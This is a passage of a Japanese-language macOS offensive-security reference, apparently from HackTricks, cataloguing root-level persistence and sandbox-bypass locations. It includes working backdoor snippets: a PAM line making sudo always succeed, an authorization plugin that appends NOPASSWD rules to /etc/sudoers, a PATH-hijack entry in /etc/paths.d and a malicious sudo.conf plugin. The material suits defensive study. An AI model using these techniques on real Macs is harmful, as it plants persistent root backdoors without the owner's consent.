**Python 3.15 以降**では、サイトディレクトリに `<name>.start` を置き、`pkg.mod:callable` 形式のエントリーポイントを記述することもできます。アプリケーションがそのパッケージをインポートしない場合でも、site モジュールはインタープリターの起動時にそのモジュールをインポートし、引数なしの関数を呼び出します。たとえば、`foo.start` に `foo.submod:initialize` が記述されていると、ユーザーコードより先に `foo.submod.initialize()` が呼び出されます。有効なサイトディレクトリに書き込めるパッケージや主体は、この起動経路を利用できます。これは macOS に限られません。`foo.start` と `foo.pth` が併存する場合、Python 3.15 以降は `.start` のエントリーを優先して `.pth` の import 行をスキップします。一方、古いインタープリターは `.start` を無視し、`.pth` の行を引き続き実行します。インタープリターをまたいで wheel をテストする際には、このバージョン差が重要です。<sup>[[58]](#references)[[59]](#references)[[60]](#references)</sup>

以下の PoC は macOS 26.5.2 で実行しました。このテストでは `PYTHONUSERBASE` を使ってユーザーサイトを一時ディレクトリに移動し、実際のユーザーサイトは変更していません。

```python
import os, pathlib, subprocess, tempfile

with tempfile.TemporaryDirectory(prefix='ht-python-site-') as root:
    env = os.environ.copy()
    env['PYTHONUSERBASE'] = root
    env.pop('PYTHONNOUSERSITE', None)
    user_site = pathlib.Path(subprocess.check_output(
        ['python3', '-m', 'site', '--user-site'], env=env, text=True
    ).strip())
    user_site.mkdir(parents=True)
    pth_marker = pathlib.Path(root) / 'pth.marker'
    user_marker = pathlib.Path(root) / 'user.marker'
    (user_site / 'ht_probe.pth').write_text(
        'import pathlib; pathlib.Path(' + repr(str(pth_marker)) + ').touch()\n'
    )
    (user_site / 'usercustomize.py').write_text(
        'import pathlib; pathlib.Path(' + repr(str(user_marker)) + ').touch()\n'
    )
    subprocess.run(['python3', '-c', 'pass'], env=env, check=True)
    print('pth:', pth_marker.exists(), 'usercustomize:', user_marker.exists())
```

両方のマーカーが表示されました。このテストでは、`-s`、`-I`、または `-S` を指定して再実行すると、**ユーザーサイト**のマーカーはいずれも表示されませんでした。グローバルなサイトディレクトリ内の `sitecustomize` はテストしていません。

## <span class="translation-source-anchor" id="root-sandbox-bypass"></span>ルートサンドボックスのバイパス

> [!TIP]
> ここでは、**サンドボックスをバイパス**して、**root**権限で**ファイルに書き込む**だけで何かを実行できるようにする起動場所や、その他の**特殊な条件**を必要とする起動場所を確認できます。

### <span class="translation-source-anchor" id="periodic"></span>定期的な

> [!CAUTION]
> **歴史的な仕組み：** macOS 26.5.2のテストマシンには、`/usr/sbin/periodic`、`/etc/defaults/periodic.conf`、`/etc/periodic`、および`com.apple.periodic-*`のlaunch daemonは存在しません。現在のシステムで`/etc/periodic`を作成しても、その中身がスケジュール実行されるとは限りません。以下の例を使用する前に、対象のリリースでコマンドと有効なスケジューラの両方が存在することを確認してください。

解説：[https://theevilbit.github.io/beyond/beyond_0019/](https://theevilbit.github.io/beyond/beyond_0019/)<sup>[[27]](#references)</sup>

- サンドボックスのバイパスに有用：[🟠](https://emojipedia.org/large-orange-circle)
  - ただし、root権限が必要
- TCCのバイパス：[🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-31"></span>場所

- `/etc/periodic/daily`, `/etc/periodic/weekly`, `/etc/periodic/monthly`, `/usr/local/etc/periodic`
  - root権限が必要
  - **トリガー**：時刻が来たとき
- `/etc/daily.local`、`/etc/weekly.local`、または`/etc/monthly.local`
  - root権限が必要
  - **トリガー**：時刻が来たとき

#### <span class="translation-source-anchor" id="description--exploitation-23"></span>説明と悪用方法

古いリリースでは、periodicスクリプト（**`/etc/periodic`**）は、`/System/Library/LaunchDaemons/com.apple.periodic*`にある**launch daemon**によってスケジュール実行されていました。macOS Big Sur 11.5以降、periodicの実行プログラムは、periodicディレクトリ内のスクリプトを**各ファイルの所有者**として実行するようになり、これにより、以前の権限昇格経路が塞がれました。<sup>[[27]](#references)</sup>以下のコマンドとディレクトリ一覧は過去の出力であり、macOS 26.5.2でのテスト結果ではありません。

```bash
# Launch daemons that will execute the periodic scripts
ls -l /System/Library/LaunchDaemons/com.apple.periodic*
-rw-r--r--  1 root  wheel  887 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-daily.plist
-rw-r--r--  1 root  wheel  895 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-monthly.plist
-rw-r--r--  1 root  wheel  891 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-weekly.plist

# The scripts located in their locations
ls -lR /etc/periodic
total 0
drwxr-xr-x  11 root  wheel  352 May 13 00:29 daily
drwxr-xr-x   5 root  wheel  160 May 13 00:29 monthly
drwxr-xr-x   3 root  wheel   96 May 13 00:29 weekly

/etc/periodic/daily:
total 72
-rwxr-xr-x  1 root  wheel  1642 May 13 00:29 110.clean-tmps
-rwxr-xr-x  1 root  wheel   695 May 13 00:29 130.clean-msgs
[...]

/etc/periodic/monthly:
total 24
-rwxr-xr-x  1 root  wheel   888 May 13 00:29 199.rotate-fax
-rwxr-xr-x  1 root  wheel  1010 May 13 00:29 200.accounting
-rwxr-xr-x  1 root  wheel   606 May 13 00:29 999.local

/etc/periodic/weekly:
total 8
-rwxr-xr-x  1 root  wheel  620 May 13 00:29 999.local
```

**`/etc/defaults/periodic.conf`** には、ほかにも実行されるperiodicスクリプトが示されています：

```bash
grep "Local scripts" /etc/defaults/periodic.conf
daily_local="/etc/daily.local"				# Local scripts
weekly_local="/etc/weekly.local"			# Local scripts
monthly_local="/etc/monthly.local"			# Local scripts
```

`periodic`とそのlaunch daemonがインストールされ、有効になっていた古いシステムでは、`/etc/daily.local`、`/etc/weekly.local`、`/etc/monthly.local`も追加の実行経路でした。無害な読み取り専用の確認方法は次のとおりです：

```bash
test -x /usr/sbin/periodic && ls /System/Library/LaunchDaemons/com.apple.periodic-*.plist
```

> [!WARNING]
> 所有者に基づくルールは、periodicディレクトリ直下にあるスクリプトに適用されていました。歴史的な`999.local`ラッパーは、同じ所有権チェックを行わずに`/etc/daily.local`、`/etc/weekly.local`、または`/etc/monthly.local`を読み込んでいました。そのため、スケジューラがrootとして実行されると、これらのローカルファイルもrootとして実行されました。この区別とBig Sur 11.5での変更については、[元の調査](https://theevilbit.github.io/beyond/beyond_0019/)に記載されています。`periodic`が存在しない場合、これらのパスが有効だと想定してはいけません。

### PAM

解説: [Linux Hacktricks PAM](../linux-hardening/software-information/pam-pluggable-authentication-modules.md)\
解説: [https://theevilbit.github.io/beyond/beyond_0005/](https://theevilbit.github.io/beyond/beyond_0005/)<sup>[[28]](#references)</sup>

- サンドボックスの回避に有用: [🟠](https://emojipedia.org/large-orange-circle)
  - ただし、root権限が必要です
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-32"></span>場所

- 常にroot権限が必要

#### <span class="translation-source-anchor" id="description--exploitation-24"></span>説明と悪用

PAMはmacOS内での容易な実行よりも**永続化**やマルウェアに重点を置いているため、このブログでは詳しく説明しません。この手法をよりよく理解するには、**解説記事を読んでください**。<sup>[[28]](#references)</sup>

PAMモジュールを確認するには:

```bash
ls -l /etc/pam.d
```

PAMを悪用する永続化／権限昇格の手法は、/etc/pam.d/sudoのモジュールを変更し、先頭に次の行を追加するだけで実行できます:

```bash
auth       sufficient     pam_permit.so
```

すると、次のような**見た目になります** :

```bash
# sudo: auth account password session
auth       sufficient     pam_permit.so
auth       include        sudo_local
auth       sufficient     pam_smartcard.so
auth       required       pam_opendirectory.so
account    required       pam_permit.so
password   required       pam_deny.so
session    required       pam_permit.so
```

そのため、**`sudo`を使った操作はすべて成功します**。

> [!CAUTION]
> このディレクトリはTCCによって保護されているため、ユーザーにアクセス許可を求めるプロンプトが表示される可能性が非常に高いことに注意してください。

もう1つの良い例はsuです。PAMモジュールにパラメーターを渡すこともできることがわかります（このファイルをバックドア化することもできます）。

```bash
cat /etc/pam.d/su
# su: auth account session
auth       sufficient     pam_rootok.so
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
```

### <span class="translation-source-anchor" id="authorization-plugins"></span>認証プラグイン

解説: [https://theevilbit.github.io/beyond/beyond_0028/](https://theevilbit.github.io/beyond/beyond_0028/)<sup>[[29]](#references)</sup>\
解説: [https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)<sup>[[30]](#references)</sup>

- サンドボックスの回避に有用: [🟠](https://emojipedia.org/large-orange-circle)
  - ただし、root権限と追加の設定が必要です
- TCCの回避: ???

#### <span class="translation-source-anchor" id="location-33"></span>場所

- `/Library/Security/SecurityAgentPlugins/`
  - root権限が必要
  - また、認証データベースがこのプラグインを使用するように設定する必要があります

#### <span class="translation-source-anchor" id="description--exploitation-25"></span>説明と悪用方法

ユーザーのログイン時に実行され、永続化を維持する認証プラグインを作成できます。このようなプラグインの作成方法の詳細については、以前の解説記事を確認してください（ただし、記述に不備があると自分自身を締め出してしまい、リカバリモードからMacを修復する必要が生じることがあるので注意してください）。<sup>[[29]](#references)[[30]](#references)</sup>

```objectivec
// Compile the code and create a real bundle
// gcc -bundle -framework Foundation main.m -o CustomAuth
// mkdir -p CustomAuth.bundle/Contents/MacOS
// mv CustomAuth CustomAuth.bundle/Contents/MacOS/

#import <Foundation/Foundation.h>

__attribute__((constructor)) static void run()
{
    NSLog(@"%@", @"[+] Custom Authorization Plugin was loaded");
    system("echo \"%staff ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers");
}
```

バンドルを読み込み先に**移動**します：

```bash
cp -r CustomAuth.bundle /Library/Security/SecurityAgentPlugins/
```

最後に、このプラグインを読み込むための**ルール**を追加します：

```bash
cat > /tmp/rule.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
            <key>class</key>
            <string>evaluate-mechanisms</string>
            <key>mechanisms</key>
            <array>
                <string>CustomAuth:login,privileged</string>
            </array>
        </dict>
</plist>
EOF

security authorizationdb write com.asdf.asdf < /tmp/rule.plist
```

**`evaluate-mechanisms`** は、認証フレームワークに対して**認証のために外部メカニズムを呼び出す**必要があることを伝えます。また、**`privileged`** を指定すると、root権限で実行されます。

次のようにして実行します：

```bash
security authorize com.asdf.asdf
```

すると、**staffグループにsudo**アクセス権が付与されます（`/etc/sudoers`を読んで確認してください）。

### Man.conf

解説記事：[https://theevilbit.github.io/beyond/beyond_0030/](https://theevilbit.github.io/beyond/beyond_0030/)<sup>[[31]](#references)</sup>

- サンドボックスの回避に有用：[🟠](https://emojipedia.org/large-orange-circle)
  - ただし、root権限が必要で、ユーザーがmanを使う必要があります
- TCCの回避：[🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-34"></span>場所

- **`/private/etc/man.conf`**
  - root権限が必要
  - **`/private/etc/man.conf`**：manを使うたびに実行

#### <span class="translation-source-anchor" id="description--exploit-3"></span>説明と悪用方法

設定ファイル **`/private/etc/man.conf`** には、manのドキュメントファイルを開くときに使用するバイナリ／スクリプトが指定されています。そのため、実行ファイルのパスを変更すれば、ユーザーがmanでドキュメントを読むたびにバックドアを実行できます。<sup>[[31]](#references)</sup>

例として、**`/private/etc/man.conf`** に次のように設定します：

```
MANPAGER /tmp/view
```

そして、`/tmp/view`を次の内容で作成します：

```bash
#!/bin/zsh

touch /tmp/manconf

/usr/bin/less -s
```

### Apache2

**解説記事**：[https://theevilbit.github.io/beyond/beyond_0025/](https://theevilbit.github.io/beyond/beyond_0025/)<sup>[[32]](#references)</sup>

- サンドボックスの回避に有用：[🟠](https://emojipedia.org/large-orange-circle)
  - ただし、root権限が必要で、Apacheが起動している必要があります
- TCCのバイパス: [🔴](https://emojipedia.org/large-red-circle)
  - httpdにはエンタイトルメントがありません

#### <span class="translation-source-anchor" id="location-35"></span>場所

- **`/etc/apache2/httpd.conf`**
  - root権限が必要
  - トリガー: Apache2の起動時

#### <span class="translation-source-anchor" id="description--exploit-4"></span>説明とエクスプロイト

`/etc/apache2/httpd.conf`で、次のような行を追加してモジュールを読み込むよう指定できます:<sup>[[32]](#references)</sup>

```bash
LoadModule my_custom_module /Users/Shared/example.dylib "My Signature Authority"
```

これにより、コンパイルしたモジュールがApacheによって読み込まれます。ただし、**有効なApple証明書で署名する**か、システムに**新しい信頼済み証明書を追加**して、それを使って**署名する**必要があります。

次に、必要であれば、サーバーが起動することを確認するために、次を実行できます:

```bash
sudo launchctl load -w /System/Library/LaunchDaemons/org.apache.httpd.plist
```

Dylbのコード例:

```objectivec
#include <stdio.h>
#include <syslog.h>

__attribute__((constructor))
static void myconstructor(int argc, const char **argv)
{
     printf("[+] dylib constructor called from %s\n", argv[0]);
     syslog(LOG_ERR, "[+] dylib constructor called from %s\n", argv[0]);
}
```

### <span class="translation-source-anchor" id="bsm-audit-framework"></span>BSM監査フレームワーク

解説: [https://theevilbit.github.io/beyond/beyond_0031/](https://theevilbit.github.io/beyond/beyond_0031/)<sup>[[33]](#references)</sup>

- サンドボックスのバイパスに有用: [🟠](https://emojipedia.org/large-orange-circle)
  - ただし、root権限が必要で、auditdが起動しており、警告を発生させる必要があります
- TCCのバイパス: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-36"></span>場所

- **`/etc/security/audit_warn`**
  - root権限が必要
  - **トリガー**: auditdが警告を検知したとき

#### <span class="translation-source-anchor" id="description--exploit-5"></span>説明とエクスプロイト

auditdが警告を検知すると、スクリプト **`/etc/security/audit_warn`** が**実行**されます。そのため、そこにペイロードを追加できます。<sup>[[33]](#references)</sup>

```bash
echo "touch /tmp/auditd_warn" >> /etc/security/audit_warn
```

`sudo audit -n`で警告を強制的に発生させることができます。

### <span class="translation-source-anchor" id="startup-items"></span>スタートアップ項目

> [!CAUTION] > **これは非推奨のため、これらのディレクトリには何も見つからないはずです。**

**StartupItem**は、`/Library/StartupItems/`または`/System/Library/StartupItems/`内に配置するディレクトリです。このディレクトリを作成したら、次の2つのファイルを含める必要があります。

1. **rcスクリプト**：起動時に実行されるシェルスクリプトです。
2. **plistファイル**：`StartupParameters.plist`という名前で、さまざまな設定が含まれています。

起動プロセスで認識され、使用されるように、rcスクリプトと`StartupParameters.plist`ファイルの両方を**StartupItem**ディレクトリ内に正しく配置してください。

{{#tabs}}
{{#tab name="StartupParameters.plist"}}

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Description</key>
        <string>This is a description of this service</string>
    <key>OrderPreference</key>
        <string>None</string> <!--Other req services to execute before this -->
    <key>Provides</key>
    <array>
        <string>superservicename</string> <!--Name of the services provided by this file -->
    </array>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="superservicename"}}

```bash
#!/bin/sh
. /etc/rc.common

StartService(){
    touch /tmp/superservicestarted
}

StopService(){
    rm /tmp/superservicestarted
}

RestartService(){
    echo "Restarting"
}

RunService "$1"
```

{{#endtab}}
{{#endtabs}}

### ~~emond~~

> [!CAUTION]
> このコンポーネントはmacOSで見つからなかったため、詳細については解説記事をご覧ください。

解説記事：[https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

Appleが導入した**emond**は、未完成、あるいは開発が放棄された可能性があるものの、今も利用できるログ記録の仕組みです。Mac管理者にとって特に有用ではありませんが、このあまり知られていないサービスは、脅威アクターがひそかに永続化する手段として利用できる可能性があり、ほとんどのmacOS管理者には気づかれないでしょう。<sup>[[34]](#references)</sup>

このサービスの存在を知っていれば、**emond**の悪用を見つけるのは簡単です。このサービスのLaunchDaemonは、実行するスクリプトを1つのディレクトリから探します。これを調べるには、次のコマンドを使用します。

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

解説記事：[https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="location-37"></span>場所

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - root権限が必要
  - **トリガー**：XQuartzを使用

#### <span class="translation-source-anchor" id="description--exploit-6"></span>説明と悪用

XQuartzは**macOSにはもうインストールされていません**。詳細については解説記事をご覧ください。<sup>[[3]](#references)</sup>

### ~~kext~~

> [!CAUTION]
> kextのインストールはroot権限があっても非常に複雑なため、エクスプロイトがない限り、実用的なサンドボックス脱出や永続化の手法とは見なされません。

#### <span class="translation-source-anchor" id="location-38"></span>場所

KEXTをスタートアップ項目としてインストールするには、**次のいずれかの場所にインストールする必要があります**。

- `/System/Library/Extensions`
  - OS Xオペレーティングシステムに組み込まれているKEXTファイル。
- `/Library/Extensions`
  - サードパーティ製ソフトウェアによってインストールされたKEXTファイル

現在読み込まれているkextファイルは、次のコマンドで一覧表示できます。

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

詳しくは[**カーネル拡張機能についてのこのセクションを確認してください**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers)。

### ~~amstoold~~

解説: [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### <span class="translation-source-anchor" id="location-39"></span>場所

- **`/usr/local/bin/amstoold`**
  - root権限が必要

#### <span class="translation-source-anchor" id="description--exploitation-26"></span>説明と悪用方法

どうやら、`plist`（`/System/Library/LaunchAgents/com.apple.amstoold.plist`）はXPCサービスを公開しながら、このバイナリを使用していたようです……問題は、そのバイナリが存在しなかったことです。そこで、そこに何かを配置しておけば、XPCサービスが呼び出されたときに、そのバイナリが実行されます。<sup>[[35]](#references)</sup>

現在のmacOSでは、これはもう見つけられません。

### ~~xsanctl~~

解説: [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### <span class="translation-source-anchor" id="location-40"></span>場所

- **`/Library/Preferences/Xsan/.xsanrc`**
  - root権限が必要
  - **実行条件**: サービスが実行されたとき（まれ）

#### <span class="translation-source-anchor" id="description--exploit-7"></span>説明と悪用方法

このスクリプトが実行されることはあまりないようで、現在のmacOSでは見つけることさえできませんでした。詳しくは解説記事を確認してください。<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

> [!CAUTION] > **これは最近のmacOSバージョンでは動作しません**

ここに**起動時に実行されるコマンド**を配置することもできます。通常のrc.commonスクリプトの例:

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### <span class="translation-source-anchor" id="launchd-boot-tasks"></span>launchdの起動タスク

解説: [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- サンドボックスの回避に有用: [🔴](https://emojipedia.org/large-red-circle)（root権限が必要）
- root権限が必要です。また、パスに応じて**SIPの回避**、または **`kTCCServiceSystemPolicySysAdminFiles`**/フルディスクアクセスの権限が必要です

#### <span class="translation-source-anchor" id="location-41"></span>場所

`launchd`は、初期段階の「起動タスク」を記述したplistを、**`__TEXT,__config`** セクションに埋め込んでいます。そこには、デフォルトでは**存在しない**スクリプトやバイナリがいくつか参照されており、攻撃者が作成できます:

- SIPバイパス対象: **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- TCC/FDA対象: **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`**（`rc.netboot`はSequoia以降にのみ存在）

#### <span class="translation-source-anchor" id="description--exploitation-27"></span>説明と悪用方法

埋め込みタスクテーブルをダンプして、`launchd`が実行するファイルとサポートされているキー（`Program`、`ProgramArguments`、`PerformAfterUserspaceReboot`、`RequireSuccess`…）を確認します:

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

参照されているファイル（例: `/etc/rc.server`）を作成すると、次回の（ユーザー空間）再起動時に`launchd`がそのファイルを実行します。最も有用なエントリはSIPによって制限されているか、TCCのSysAdminFiles/フルディスクアクセスが必要なため、これはroot権限が必要な、再起動をトリガーとする手法です。<sup>[[40]](#references)</sup>

### <span class="translation-source-anchor" id="nvram-apple-trusted-trampoline"></span>~~NVRAM（`apple-trusted-trampoline`）~~

解説: [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

`rc.trampoline`ブートタスクは、起動時に`apple-trusted-trampoline`NVRAM変数に保存された**プラットフォーム（Apple署名済み）バイナリ**を実行します、ただし、**`rc.trampoline=1`ブート引数が設定され、SIPが無効になっている場合に限ります**（サイズ上限は約390&nbsp;KBで、処理をブロックせず速やかに戻る必要があります）。**root権限、SIPの無効化、Apple署名済みペイロード**が必要なため、実際の環境で永続化に使うのは事実上困難であり、網羅性のためにのみここに記載しています。<sup>[[41]](#references)</sup>

### <span class="translation-source-anchor" id="etcpaths-and-etcpathsd-path-hijack"></span>/etc/pathsと/etc/paths.d（PATHの乗っ取り）

- サンドボックスのバイパスに有用: [🔴](https://emojipedia.org/large-red-circle)（書き込みにはroot権限が必要）
- root権限が必要

#### <span class="translation-source-anchor" id="location-42"></span>場所

- **`/etc/paths`** と **`/etc/paths.d/*`** — **`path_helper`** が読み取ります（ `/etc/zprofile`から呼び出され）、ログイン時にデフォルトの`PATH`を構成します。

#### <span class="translation-source-anchor" id="description--exploitation-28"></span>説明と悪用方法

どちらもroot所有です。`/etc/paths`を編集するか`/etc/paths.d/`にファイルを置いて、攻撃者が制御するディレクトリを先頭に追加すると、新しいログインシェルすべての`PATH`の前方にそのディレクトリが現れ、そのため、よく使われるコマンド（`ls`、`git`など）と同じ名前の悪意あるバイナリが本物を**隠蔽**し、被害者が次にそのコマンドを実行したときに起動します。

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### <span class="translation-source-anchor" id="storagekitd-sip-bypass-cve-2024-44243"></span>storagekitdによるSIPバイパス（CVE-2024-44243）

解説: [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

- サンドボックスのバイパスに有用: [🔴](https://emojipedia.org/large-red-circle)（root権限が必要）
- root権限が必要。結果として**SIPをバイパス**します。影響を受けるmacOSは**15.0～15.1**、**15.2**で修正済み

#### <span class="translation-source-anchor" id="location-43"></span>場所

- ファイルシステムバンドルを **`/Library/Filesystems/`** に配置します。

#### <span class="translation-source-anchor" id="description--exploitation-29"></span>説明と悪用

`storagekitd`はエンタイトルメント **`com.apple.rootless.install.heritable`** を持ち、SIPを回避できるこの機能を**継承した**ファイルシステムバンドルのバイナリを起動していました。悪意のあるファイルシステムバンドルを仕込むことで、攻撃者はSIPを回避してコードを実行し、**永続的なカーネル拡張**をインストールしたり、SIPで保護された`LaunchDaemon`ディレクトリに書き込んだりできます—— 通常の保護をすり抜けて存続する永続化手法です。<sup>[[46]](#references)</sup>AppleはmacOS Sequoia 15.2で修正しました。

### <span class="translation-source-anchor" id="sudo-plugins-etcsudoconf"></span>sudoプラグイン（/etc/sudo.conf）

解説：[sudoプラグインの作成について（sigma-star）](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- サンドボックス回避に有用：[🔴](https://emojipedia.org/large-red-circle)（`/etc/sudo.conf`への書き込みにはroot権限が必要）
- インストールにはroot権限が必要です。インストール後、プラグインは**すべての`sudo`実行時に**（setuid-rootコンテキストで）動作します

#### <span class="translation-source-anchor" id="location-44"></span>場所

- **`/etc/sudo.conf`** — `Plugin`行で、共有オブジェクトを **`/usr/libexec/sudo/`**（または絶対パス）から読み込みます。デフォルトでは存在せず（sudoは組み込みポリシーを使用）、新規作成すれば確実なフックになります。

#### <span class="translation-source-anchor" id="description--exploitation-30"></span>説明と悪用

`sudo`は`/etc/sudo.conf`からポリシー、承認、監査の各プラグインを読み込みます。`sudo`はsetuid-rootであるため、悪意のある共有オブジェクトプラグインは、ユーザーが`sudo`を実行するたびに**root権限で実行されます**。これは永続的なroot権限の維持につながり、各sudoコマンドも監視できます。<sup>[[51]](#references)</sup>macOSには、プラグインAPIに対応したsudo 1.9.xが付属しています。

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### <span class="translation-source-anchor" id="coremediaio-dal-plug-ins"></span>CoreMediaIO DALプラグイン

解説：[https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
最小限の例：[https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **レガシー機構：** macOS 12.3以降、非推奨です。macOS 14.1以降では、レガシーのビデオプラグインはデフォルトで無効になっています。この方法を使うには、ユーザーが復旧環境からレガシービデオのサポートを復元する必要があります。ディレクトリに書き込み可能なだけでは不十分です。[Appleの現行サポートガイダンス](https://support.apple.com/en-us/108387)。
- プラグインディレクトリへの書き込みにはroot権限が必要です。コード実行の可否は、DALプラグインを読み込む互換性のあるクライアントに依存します。macOS 26では実行時テストを行っていません。

#### <span class="translation-source-anchor" id="location-45"></span>場所

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - root権限が必要
  - **トリガー：** 互換性のあるカメラクライアントは、**レガシーサポートが復元された後**にデバイスを列挙します。クライアントライブラリの検証により、サードパーティ製プラグインがブロックされる場合があります。

#### <span class="translation-source-anchor" id="description--exploitation-31"></span>説明と悪用

CoreMediaIOの**D‌AL**（Device Abstraction Layer）プラグインは、一部のカメラアプリケーションによってプロセス内に読み込まれていました。Appleの[カメラ拡張機能の説明](https://developer.apple.com/videos/play/wwdc2022/10022/)では、従来のDALプラグインはFaceTime、QuickTime Player、Photo Boothでは**動作しなかった**こと、また多くのほかのクライアントがライブラリ検証を適用することが明記されています。最新の[Core Media I/O拡張機能](https://developer.apple.com/documentation/coremediaio)は、個別のインストールおよび承認モデルを備え、別プロセスで実行されます。この歴史的なプロセス内手法は、現在のmacOSでカメラのTCCを一般的に回避できることを意味するものではありません。<sup>[[53]](#references)[[54]](#references)</sup>

macOS 26での読み取り専用の確認：`/Library/CoreMediaIO/Plug-Ins/DAL`が存在し、root所有です。従来のサポートも、いずれかのクライアントで読み込まれることも確認していません。

### <span class="translation-source-anchor" id="directory-service-plugins"></span>Directory Serviceプラグイン

解説：[https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **従来の条件付きメカニズム：** インストールにはroot権限が必要で、実際に設定され読み込まれるプラグインが必要です。DirectoryServiceのプラグインAPIは非推奨です。これを起動時のトリガーと見なす前に、対象MacのOpen Directory設定を確認してください。

#### <span class="translation-source-anchor" id="location-46"></span>場所

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - root権限が必要
